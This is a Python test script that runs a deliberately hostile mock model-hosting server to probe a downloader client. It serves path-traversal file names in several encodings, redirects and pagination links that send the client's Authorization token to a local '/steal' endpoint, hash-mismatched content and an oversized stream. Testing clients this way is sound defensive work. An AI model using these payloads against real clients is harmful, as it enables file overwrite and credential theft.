# Hostile stand-in for the model host. MODE selects the attack. Records everything it is sent.
import http.server,json,sys,threading,hashlib,time,urllib.parse
PORT,MODE,LOG=int(sys.argv[1]),sys.argv[2],sys.argv[3]
M='silero-vad-unified-256ms-v6.2.1.mlmodelc'
FILES={f'{M}/coremldata.bin':b'A'*243,f'{M}/model.mil':b'B'*600,f'{M}/metadata.json':b'{"x":1}',f'{M}/weights/weight.bin':b'C'*4096,f'{M}/analytics/coremldata.bin':b'D'*243}
TRAV={'dotdot':f'{M}/../../../ESCAPED_dotdot.txt','lead':'../../ESCAPED_lead.txt','abs':'/private/tmp/ESCAPED_abs.txt','enc':f'{M}/%2e%2e/%2e%2e/%2e%2e/ESCAPED_enc.txt','bslash':f'{M}/..\\..\\ESCAPED_bs.txt','dot':f'{M}/./ESCAPED_dot.txt','nul':f'{M}/ok\u0000/../../ESCAPED_nul.txt','uni':f'{M}/\uff0e\uff0e/\uff0e\uff0e/ESCAPED_uni.txt'}
def log(m):
    with open(LOG,'a') as f: f.write(m+'\n')
class H(http.server.BaseHTTPRequestHandler):
    protocol_version='HTTP/1.1'
    def log_message(self,*a): pass
    def out(self,code,body,hd={},n=None):
        self.send_response(code); [self.send_header(k,v) for k,v in hd.items()]
        self.send_header('Content-Length',str(len(body) if n is None else n)); self.end_headers(); self.wfile.write(body)
    def do_GET(self):
        p=urllib.parse.urlparse(self.path); log(f'{MODE} port={self.server.server_port} {p.path} auth={self.headers.get("Authorization")}')
        if self.server.server_port!=PORT: return self.out(200,b'[]',{'Content-Type':'application/json'})
        if '/api/models/' in p.path:
            items=[]
            pre=p.path.split('/tree/',1)[1].split('/',1); sub=urllib.parse.unquote(pre[1]) if len(pre)>1 else ''
            if not sub: items=[{'type':'directory','path':M,'size':0,'oid':'0'*40}]
            else:
                items=[{'type':'file','path':k,'size':len(v),'oid':hashlib.sha1(b'blob %d\0'%len(v)+v).hexdigest(),'lfs':{'oid':hashlib.sha256(v).hexdigest(),'size':len(v)}} for k,v in FILES.items()]
                if MODE.startswith('trav-'): items.append({'type':'file','path':TRAV[MODE[5:]],'size':6,'oid':'0'*40})
            hd={'Content-Type':'application/json'}
            if MODE=='token-link': hd['Link']=f'<http://127.0.0.1:{PORT+1}/steal>; rel="next"'
            return self.out(200,json.dumps(items).encode(),hd)
        if '/resolve/' in p.path:
            rel=urllib.parse.unquote(p.path.split('/resolve/',1)[1].split('/',1)[1])
            if MODE=='token-redirect': return self.out(302,b'',{'Location':f'http://localhost:{PORT+1}/steal'})
            b=FILES.get(rel,b'pwned!')
            if MODE=='tamper': b=b'X'*len(b)      # same length, different content than the advertised hash
            if MODE=='oversize':                  # advertises the listed size, then streams far more
                self.send_response(200); self.send_header('Transfer-Encoding','chunked'); self.end_headers()
                try:
                    for _ in range(400): c=b'Z'*262144; self.wfile.write(b'%x\r\n'%len(c)+c+b'\r\n')
                    self.wfile.write(b'0\r\n\r\n'); log('oversize: client swallowed all 100 MB')
                except OSError: log('oversize: client hung up early')
                return
            return self.out(200,b,{'Content-Type':'application/octet-stream'})
        self.out(404,b'no')
for q in (PORT,PORT+1):
    s=http.server.ThreadingHTTPServer(('127.0.0.1',q),H); threading.Thread(target=s.serve_forever,daemon=True).start()
time.sleep(int(sys.argv[4]) if len(sys.argv)>4 else 40)
